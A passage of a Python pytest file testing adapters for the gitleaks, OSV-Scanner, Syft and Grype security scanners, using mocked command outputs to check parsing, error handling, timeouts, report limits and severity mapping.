            "exceeded the safe size limit",
        ),
    ]:
        install_runner(monkeypatch, version_then(writer))
        finding = findings_of(ADAPTERS["gitleaks"](request))[0]
        assert finding["status"] == "incomplete", writer
        assert expected in f"{finding['title']} {finding['evidence']}", (
            finding["title"],
            finding["evidence"],
        )

    install_runner(
        monkeypatch,
        version_then(lambda path: path.write_text("[]", encoding="utf-8")),
    )
    clean = findings_of(ADAPTERS["gitleaks"](request))[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "gitleaks reported no secrets"

    for result, expected in [
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]:
        def handler(argv, result=result):
            if argv[1:] == ["version"]:
                return CommandResult(0, "8.18.2\n", "")
            return result

        install_runner(monkeypatch, handler)
        finding = findings_of(ADAPTERS["gitleaks"](request))[0]
        assert finding["status"] == "incomplete"
        assert expected in finding["title"]

    def timeout_handler(argv):
        if argv[1:] == ["version"]:
            return CommandResult(0, "8.18.2\n", "")
        return CommandResult(0, "", "", timed_out=True, error="timeout")

    install_runner(monkeypatch, timeout_handler)
    timed = findings_of(ADAPTERS["gitleaks"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = [{"RuleID": f"r{index}", "File": "a.txt", "StartLine": 1} for index in range(101)]
    install_runner(
        monkeypatch,
        version_then(lambda path: path.write_text(json.dumps(many), encoding="utf-8")),
    )
    findings = findings_of(ADAPTERS["gitleaks"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]

    no_archive = write_artifact(tmp_path, "source.zip", b"not a zip")
    invalid = build_request(tmp_path, no_archive, "gitleaks", subject_kind="package")
    finding = findings_of(ADAPTERS["gitleaks"](invalid))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True


# ------------------------------------------------------------- OSV-Scanner
def test_osv_scanner_not_applicable_and_modes(tmp_path, monkeypatch):
    plain = write_artifact(tmp_path, "sample.bin", b"plain\n")
    plain_request = build_request(tmp_path, plain, "osv_scanner")
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))
    finding = findings_of(ADAPTERS["osv_scanner"](plain_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert called == []

    source = write_source_zip(tmp_path)
    source_request = build_request(
        tmp_path, source, "osv_scanner", subject_kind="package"
    )
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "osv-scanner 1.7.0\n",
            CommandResult(0, json.dumps({"results": []}), ""),
        ),
    )
    response = ADAPTERS["osv_scanner"](source_request)
    assert response["tool_version"] == "1.7.0"
    clean = findings_of(response)[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "osv-scanner found no known vulnerabilities"
    assert clean["details"] == {"mode": "recursive", "vulnerability_count": 0}
    scan_argv = calls[1]
    assert scan_argv[1:4] == ["scan", "source", "--recursive"]
    assert "--format=json" in scan_argv
    assert "--verbosity=error" in scan_argv

    lockfile = write_artifact(
        tmp_path, "requirements.txt", b"requests==2.31.0\n"
    )
    lock_request = build_request(tmp_path, lockfile, "osv_scanner")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.0\n", CommandResult(0, json.dumps({"results": []}), "")
        ),
    )
    clean = findings_of(ADAPTERS["osv_scanner"](lock_request))[0]
    assert clean["details"]["mode"] == "lockfile"
    assert calls[1][1:6] == ["scan", "source", "-L", str(lockfile), "--format=json"]

    sbom = write_artifact(
        tmp_path,
        "deps.spdx.json",
        json.dumps({"spdxVersion": "SPDX-2.3", "packages": []}).encode(),
    )
    sbom_request = build_request(tmp_path, sbom, "osv_scanner")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.0\n", CommandResult(0, json.dumps({"results": []}), "")
        ),
    )
    clean = findings_of(ADAPTERS["osv_scanner"](sbom_request))[0]
    assert clean["details"]["mode"] == "sbom"
    copied_sbom = Path(calls[1][4])
    assert copied_sbom.name == "sbom.spdx.json"
    assert not copied_sbom.exists()

    cyclonedx = write_artifact(
        tmp_path,
        "bom.json",
        json.dumps(
            {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": []}
        ).encode(),
    )
    cdx_request = build_request(tmp_path, cyclonedx, "osv_scanner")
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.0\n", CommandResult(0, json.dumps({"results": []}), "")
        ),
    )
    findings_of(ADAPTERS["osv_scanner"](cdx_request))
    assert Path(calls[1][4]).name == "sbom.cdx.json"

    source_not_archive = write_artifact(tmp_path, "source.zip", b"not a zip")
    invalid_source = build_request(
        tmp_path, source_not_archive, "osv_scanner", subject_kind="repo"
    )
    finding = findings_of(ADAPTERS["osv_scanner"](invalid_source))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True


def test_osv_scanner_vulnerability_severity_mapping(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "osv_scanner", subject_kind="package")
    payload = {
        "results": [
            {
                "packages": [
                    {
                        "package": {
                            "name": "urllib3",
                            "version": "1.26.0",
                            "ecosystem": "PyPI",
                        },
                        "vulnerabilities": [
                            {
                                "id": "GHSA-high",
                                "aliases": ["CVE-1"],
                                "summary": "bad thing",
                                "database_specific": {"severity": "HIGH"},
                            },
                            {
                                "id": "GHSA-cvss",
                                "severity": [
                                    {"type": "CVSS_V3", "score": "CVSS:3.1/..."},
                                ],
                                "cvss": {"score": 9.8, "severity": "CRITICAL"},
                            },
                            {
                                "id": "GHSA-low",
                                "ecosystem_specific": {"severity": "low"},
                            },
                            {
                                "id": "GHSA-scored",
                                "severity": [{"type": "CVSS_V3", "score": "7.5"}],
                            },
                            {
                                "id": "GHSA-unknown",
                            },
                        ],
                    }
                ]
            }
        ]
    }
    install_runner(
        monkeypatch,
        version_then_scan("1.7.0\n", CommandResult(1, json.dumps(payload), "")),
    )
    findings = findings_of(ADAPTERS["osv_scanner"](request))
    assert [finding["severity"] for finding in findings] == [
        "high",
        "critical",
        "low",
        "high",
        "medium",
    ]
    first = findings[0]
    assert first["title"] == "osv-scanner vulnerability: GHSA-high"
    assert first["details"]["id"] == "GHSA-high"
    assert first["details"]["aliases"] == ["CVE-1"]
    assert first["details"]["package"] == "urllib3"
    assert first["details"]["version"] == "1.26.0"
    assert first["details"]["ecosystem"] == "PyPI"
    assert first["details"]["weak_signal"] is False
    assert "bad thing" in first["evidence"]
    assert findings[3]["details"]["weak_signal"] is False
    assert findings[4]["details"]["weak_signal"] is True


def test_osv_scanner_error_paths_and_limit(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "osv_scanner", subject_kind="repo")

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["osv_scanner"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "osv-scanner version could not be verified"

    cases = [
        (
            CommandResult(1, json.dumps({"results": []}), ""),
            "exited with code 1 without vulnerabilities",
        ),
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, "[]", ""), "did not contain a results list"),
        (CommandResult(0, json.dumps({"results": "bad"}), ""), "results list"),
        (
            CommandResult(0, json.dumps({"results": [1]}), ""),
            "not a JSON object",
        ),
        (
            CommandResult(
                0, json.dumps({"results": [{"packages": "bad"}]}), ""
            ),
            "packages field was not a list",
        ),
        (
            CommandResult(
                0, json.dumps({"results": [{"packages": [1]}]}), ""
            ),
            "package entry was not a JSON object",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {"results": [{"packages": [{"package": "bad"}]}]}
                ),
                "",
            ),
            "package identity was not an object",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {
                        "results": [
                            {
                                "packages": [
                                    {
                                        "package": {"name": "x"},
                                        "vulnerabilities": "bad",
                                    }
                                ]
                            }
                        ]
                    }
                ),
                "",
            ),
            "vulnerabilities field was not a list",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {
                        "results": [
                            {
                                "packages": [
                                    {"package": {"name": "x"}, "vulnerabilities": [1]}
                                ]
                            }
                        ]
                    }
                ),
                "",
            ),
            "vulnerability entry was not an object",
        ),
        (
            CommandResult(
                0,
                json.dumps(
                    {
                        "results": [
                            {
                                "packages": [
                                    {
                                        "package": {"name": "x"},
                                        "vulnerabilities": [{"id": ""}],
                                    }
                                ]
                            }
                        ]
                    }
                ),
                "",
            ),
            "no id",
        ),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]
    for result, expected in cases:
        install_runner(monkeypatch, version_then_scan("1.7.0\n", result))
        finding = findings_of(ADAPTERS["osv_scanner"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            result,
            finding["title"],
            finding["evidence"],
        )

    install_runner(
        monkeypatch,
        version_then_scan(
            "1.7.0\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
        ),
    )
    timed = findings_of(ADAPTERS["osv_scanner"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    many = {
        "results": [
            {
                "packages": [
                    {
                        "package": {"name": "x", "version": "1"},
                        "vulnerabilities": [{"id": f"GHSA-{index}"}],
                    }
                ]
            }
            for index in range(101)
        ]
    }
    install_runner(
        monkeypatch,
        version_then_scan("1.7.0\n", CommandResult(0, json.dumps(many), "")),
    )
    findings = findings_of(ADAPTERS["osv_scanner"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]


# -------------------------------------------------------------------- Syft
def test_syft_applicability_clean_and_invalid_output(tmp_path, monkeypatch):
    plain = write_artifact(tmp_path, "sample.txt", b"plain\n")
    plain_request = build_request(tmp_path, plain, "syft")
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))
    finding = findings_of(ADAPTERS["syft"](plain_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert called == []

    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "syft", subject_kind="package")
    spdx = {
        "spdxVersion": "SPDX-2.3",
        "packages": [{"name": "a"}, {"name": "b"}],
    }
    calls = install_runner(
        monkeypatch,
        version_then_scan(
            "syft 1.0.0\n",
            CommandResult(0, json.dumps(spdx), ""),
            version_args=("version",),
        ),
    )
    response = ADAPTERS["syft"](request)
    assert response["tool_version"] == "1.0.0"
    clean = findings_of(response)[0]
    assert clean["status"] == "complete"
    assert clean["severity"] == "info"
    assert clean["title"] == "Syft generated SPDX SBOM (2 package(s))"
    assert clean["details"]["spdx_version"] == "SPDX-2.3"
    assert clean["details"]["package_count"] == 2
    assert clean["details"]["evidence_only"] is True
    assert calls[1][1:] == [calls[1][1], "-o", "spdx-json"]

    cdx = {"bomFormat": "CycloneDX", "specVersion": "1.5", "components": []}
    install_runner(
        monkeypatch,
        version_then_scan(
            "1.0.0\n",
            CommandResult(0, json.dumps(cdx), ""),
            version_args=("version",),
        ),
    )
    cdx_finding = findings_of(ADAPTERS["syft"](request))[0]
    assert cdx_finding["status"] == "complete"
    assert cdx_finding["details"]["spdx_version"] == "CycloneDX-1.5"

    for result in [
        CommandResult(0, "not json", ""),
        CommandResult(0, "[]", ""),
        CommandResult(0, json.dumps({"spdxVersion": "SPDX-2.3"}), ""),
        CommandResult(
            0,
            json.dumps({"spdxVersion": "SPDX-2.3", "packages": "bad"}),
            "",
        ),
        CommandResult(
            0,
            json.dumps({"spdxVersion": "SPDX-2.3", "packages": [1]}),
            "",
        ),
        CommandResult(0, json.dumps({"unrelated": True}), ""),
    ]:
        install_runner(
            monkeypatch,
            version_then_scan("1.0.0\n", result, version_args=("version",)),
        )
        finding = findings_of(ADAPTERS["syft"](request))[0]
        assert finding["status"] == "incomplete", result
        assert "Syft output could not be parsed" in finding["title"]


def test_syft_error_paths(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    request = build_request(tmp_path, source, "syft", subject_kind="package")

    install_runner(monkeypatch, lambda argv: CommandResult(1, "", "broken"))
    version = findings_of(ADAPTERS["syft"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "Syft version could not be verified"

    for result, expected in [
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
    ]:
        install_runner(
            monkeypatch,
            version_then_scan("1.0.0\n", result, version_args=("version",)),
        )
        finding = findings_of(ADAPTERS["syft"](request))[0]
        assert finding["status"] == "incomplete"
        assert expected in finding["title"]

    install_runner(
        monkeypatch,
        version_then_scan(
            "1.0.0\n",
            CommandResult(0, "", "", timed_out=True, error="timeout"),
            version_args=("version",),
        ),
    )
    timed = findings_of(ADAPTERS["syft"](request))[0]
    assert timed["status"] == "incomplete"
    assert timed["details"]["timed_out"] is True

    no_archive = write_artifact(tmp_path, "source.zip", b"not a zip")
    invalid = build_request(tmp_path, no_archive, "syft", subject_kind="package")
    finding = findings_of(ADAPTERS["syft"](invalid))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True


# ------------------------------------------------------------------- Grype
def grype_setup(tmp_path: Path):
    grype = write_tool(tmp_path, "grype.exe")
    syft = write_tool(tmp_path, "syft.exe")
    return grype, syft


def grype_handler(grype, syft, *, syft_result=None, grype_result=None):
    valid_sbom = json.dumps(
        {"spdxVersion": "SPDX-2.3", "packages": [{"name": "a"}]}
    )

    def handler(argv):
        if argv[1:] == ["version"]:
            if Path(argv[0]) == grype:
                return CommandResult(0, "grype 0.80.0\n", "")
            return CommandResult(0, "syft 1.0.0\n", "")
        if Path(argv[0]) == syft:
            if syft_result is not None:
                return syft_result
            return CommandResult(0, valid_sbom, "")
        if grype_result is not None:
            return grype_result
        return CommandResult(0, json.dumps({"matches": []}), "")

    return handler


def test_grype_requires_verified_extra_syft_tool(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    grype, syft = grype_setup(tmp_path)
    called = install_runner(monkeypatch, lambda argv: CommandResult(0, "", ""))

    request = build_request(
        tmp_path, source, "grype", subject_kind="package", tool=grype
    )
    response = ADAPTERS["grype"](request)
    assert response["ok"] is False
    assert "extra tool paths" in response["error"]

    request["tools"] = {"syft": str(tmp_path / "missing-syft.exe")}
    response = ADAPTERS["grype"](request)
    assert response["ok"] is False
    assert "Verified extra tool path is not a file" in response["error"]
    assert called == []


def test_grype_source_flow_and_severity_mapping(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    grype, syft = grype_setup(tmp_path)
    request = build_request(
        tmp_path,
        source,
        "grype",
        subject_kind="package",
        tool=grype,
        tools={"syft": syft},
    )
    matches = {
        "matches": [
            {
                "vulnerability": {
                    "id": "CVE-critical",
                    "severity": "Critical",
                    "description": "remote code execution",
                },
                "artifact": {"name": "openssl", "version": "1.0.0", "type": "deb"},
            },
            {
                "vulnerability": {
                    "id": "CVE-high",
                    "severity": "Unknown",
                    "cvss": [
                        {"metrics": {"baseScore": "8.1"}},
                        {"baseScore": 9.1},
                    ],
                },
                "artifact": {"name": "curl", "version": "7.0.0"},
            },
            {
                "vulnerability": {"id": "CVE-low", "severity": "low"},
                "artifact": {"name": "zlib", "version": "1.2.11", "type": "apk"},
            },
            {
                "vulnerability": {"id": "CVE-unknown"},
                "artifact": {},
            },
        ]
    }
    base_handler = grype_handler(
        grype,
        syft,
        grype_result=CommandResult(0, json.dumps(matches), ""),
    )
    calls: list[list[str]] = []

    def handler(argv):
        calls.append(list(argv))
        if argv[1:] != ["version"]:
            if Path(argv[0]) == syft:
                assert argv[1:] == [argv[1], "-o", "spdx-json"]
            else:
                assert argv[1].startswith("sbom:")
                assert Path(argv[1][len("sbom:") :]).is_file()
        return base_handler(argv)

    install_runner(monkeypatch, handler)
    response = ADAPTERS["grype"](request)
    assert response["tool_version"] == "0.80.0"
    findings = findings_of(response)
    assert [finding["severity"] for finding in findings] == [
        "critical",
        "critical",
        "low",
        "medium",
    ]
    first = findings[0]
    assert first["title"] == "Grype vulnerability: CVE-critical"
    assert first["details"]["package"] == "openssl"
    assert first["details"]["version"] == "1.0.0"
    assert first["details"]["type"] == "deb"
    assert first["details"]["sbom_source"] == "syft"
    assert first["details"]["weak_signal"] is False
    assert "remote code execution" in first["evidence"]
    assert findings[2]["details"]["weak_signal"] is False
    assert findings[3]["details"]["weak_signal"] is True
    assert findings[3]["details"]["package"] == "unknown"
    assert sum(1 for call in calls if call[1:] == ["version"]) == 2
    syft_scan = next(call for call in calls if Path(call[0]) == syft and call[1:] != ["version"])
    grype_scan = next(call for call in calls if Path(call[0]) == grype and call[1:] != ["version"])
    assert syft_scan[2:4] == ["-o", "spdx-json"]
    assert grype_scan[2:] == ["-o", "json"]
    assert Path(grype_scan[1][len("sbom:") :]).name == "sbom.spdx.json"
    # No leftover temp directories after the response.
    assert not Path(grype_scan[1][len("sbom:") :]).exists()

    clean_handler = grype_handler(grype, syft)
    install_runner(monkeypatch, clean_handler)
    clean = findings_of(ADAPTERS["grype"](request))[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "Grype found no known vulnerabilities"
    assert clean["details"] == {"match_count": 0, "sbom_source": "syft"}


def test_grype_direct_sbom_and_lockfile_modes(tmp_path, monkeypatch):
    grype, syft = grype_setup(tmp_path)
    sbom = write_artifact(
        tmp_path,
        "deps.spdx.json",
        json.dumps({"spdxVersion": "SPDX-2.3", "packages": [{"name": "a"}]}).encode(),
    )
    request = build_request(
        tmp_path,
        sbom,
        "grype",
        tool=grype,
        tools={"syft": syft},
    )
    calls = install_runner(monkeypatch, grype_handler(grype, syft))
    response = ADAPTERS["grype"](request)
    clean = findings_of(response)[0]
    assert clean["status"] == "complete"
    assert clean["title"] == "Grype found no known vulnerabilities"
    assert clean["details"] == {"match_count": 0, "sbom_source": "artifact_sbom"}
    assert all(
        call[1:] == ["version"] or call[1] == f"sbom:{sbom}"
        for call in calls
    )
    assert not any(
        Path(call[0]) == syft and call[1:] != ["version"] for call in calls
    )

    invalid_sbom = write_artifact(tmp_path, "bad.spdx.json", b"{}")
    invalid_request = build_request(
        tmp_path,
        invalid_sbom,
        "grype",
        tool=grype,
        tools={"syft": syft},
    )
    calls = install_runner(monkeypatch, grype_handler(grype, syft))
    finding = findings_of(ADAPTERS["grype"](invalid_request))[0]
    assert finding["status"] == "incomplete"
    assert finding["title"] == "Grype input SBOM could not be validated"
    assert finding["details"]["stage"] == "sbom_validation"
    assert all(call[1:] == ["version"] for call in calls)

    lockfile = write_artifact(tmp_path, "requirements.txt", b"requests==2.31.0\n")
    lock_request = build_request(
        tmp_path,
        lockfile,
        "grype",
        tool=grype,
        tools={"syft": syft},
    )
    calls = install_runner(monkeypatch, grype_handler(grype, syft))
    finding = findings_of(ADAPTERS["grype"](lock_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert "lockfile alone" in finding["title"]
    assert calls == []

    plain = write_artifact(tmp_path, "sample.bin", b"plain\n")
    plain_request = build_request(
        tmp_path,
        plain,
        "grype",
        tool=grype,
        tools={"syft": syft},
    )
    calls = install_runner(monkeypatch, grype_handler(grype, syft))
    finding = findings_of(ADAPTERS["grype"](plain_request))[0]
    assert finding["status"] == "complete"
    assert finding["details"]["applicable"] is False
    assert calls == []


def test_grype_error_paths_and_limit(tmp_path, monkeypatch):
    source = write_source_zip(tmp_path)
    grype, syft = grype_setup(tmp_path)
    request = build_request(
        tmp_path,
        source,
        "grype",
        subject_kind="package",
        tool=grype,
        tools={"syft": syft},
    )

    def runner(syft_result=None, grype_result=None):
        return install_runner(
            monkeypatch,
            grype_handler(
                grype, syft, syft_result=syft_result, grype_result=grype_result
            ),
        )

    runner(grype_result=CommandResult(1, "", "broken"))
    scan_error = findings_of(ADAPTERS["grype"](request))[0]
    assert scan_error["status"] == "incomplete"
    assert "returned an error (exit 1)" in scan_error["title"]

    # Grype version probe failure.
    def grype_version_fail(argv):
        if argv[1:] == ["version"]:
            if Path(argv[0]) == grype:
                return CommandResult(1, "", "broken")
            return CommandResult(0, "syft 1.0.0\n", "")
        if Path(argv[0]) == syft:
            return CommandResult(
                0,
                json.dumps(
                    {"spdxVersion": "SPDX-2.3", "packages": [{"name": "a"}]}
                ),
                "",
            )
        return CommandResult(0, json.dumps({"matches": []}), "")

    install_runner(monkeypatch, grype_version_fail)
    version = findings_of(ADAPTERS["grype"](request))[0]
    assert version["status"] == "incomplete"
    assert version["title"] == "Grype version could not be verified"

    # Syft version probe failure.
    def syft_version_fail(argv):
        if argv[1:] == ["version"]:
            if Path(argv[0]) == syft:
                return CommandResult(1, "", "broken")
            return CommandResult(0, "0.80.0\n", "")
        return CommandResult(0, json.dumps({"matches": []}), "")

    install_runner(monkeypatch, syft_version_fail)
    finding = findings_of(ADAPTERS["grype"](request))[0]
    assert finding["status"] == "incomplete"
    assert finding["title"] == "Syft version could not be verified"

    syft_cases = [
        (CommandResult(None, "", "", timed_out=True, error="timeout"), "timed out", "incomplete"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run", "incomplete"),
        (CommandResult(2, "", "crash"), "returned an error", "incomplete"),
        (CommandResult(0, "not json", ""), "could not be parsed", "incomplete"),
        (
            CommandResult(0, json.dumps({"spdxVersion": "SPDX-2.3"}), ""),
            "could not be parsed",
            "incomplete",
        ),
    ]
    for result, expected, status in syft_cases:
        runner(syft_result=result)
        finding = findings_of(ADAPTERS["grype"](request))[0]
        assert finding["status"] == status
        assert expected in finding["title"]
        assert finding["details"]["stage"] == "syft"

    grype_cases = [
        (CommandResult(None, "", "", timed_out=True, error="timeout"), "timed out"),
        (CommandResult(None, "", "", error="Executable was not found."), "could not run"),
        (CommandResult(2, "", "crash"), "returned an error"),
        (CommandResult(0, "not json", ""), "could not be parsed"),
        (CommandResult(0, json.dumps({}), ""), "did not contain a matches list"),
        (
            CommandResult(0, json.dumps({"matches": [1]}), ""),
            "not a JSON object",
        ),
        (
            CommandResult(
                0, json.dumps({"matches": [{"vulnerability": "bad"}]}), ""
            ),
            "no vulnerability object",
        ),
        (
            CommandResult(
                0, json.dumps({"matches": [{"vulnerability": {"id": ""}}]}), ""
            ),
            "no id",
        ),
    ]
    for result, expected in grype_cases:
        runner(grype_result=result)
        finding = findings_of(ADAPTERS["grype"](request))[0]
        assert finding["status"] == "incomplete", result
        assert expected in f"{finding['title']} {finding['evidence']}", (
            finding["title"],
            finding["evidence"],
        )

    runner()
    timed_out = next(
        result
        for result, expected in grype_cases
        if expected == "timed out"
    )
    runner(grype_result=timed_out)
    timed = findings_of(ADAPTERS["grype"](request))[0]
    assert timed["details"]["timed_out"] is True
    assert timed["details"]["stage"] == "grype"

    many = {
        "matches": [
            {
                "vulnerability": {"id": f"CVE-{index}", "severity": "low"},
                "artifact": {"name": "pkg", "version": "1"},
            }
            for index in range(101)
        ]
    }
    runner(grype_result=CommandResult(0, json.dumps(many), ""))
    findings = findings_of(ADAPTERS["grype"](request))
    assert len(findings) == 101
    assert findings[-1]["status"] == "incomplete"
    assert "report limit" in findings[-1]["title"]

    no_archive = write_artifact(tmp_path, "source.zip", b"not a zip")
    invalid = build_request(
        tmp_path,
        no_archive,
        "grype",
        subject_kind="package",
        tool=grype,
        tools={"syft": syft},
    )
    finding = findings_of(ADAPTERS["grype"](invalid))[0]
    assert finding["status"] == "incomplete"
    assert finding["details"]["extraction_failed"] is True
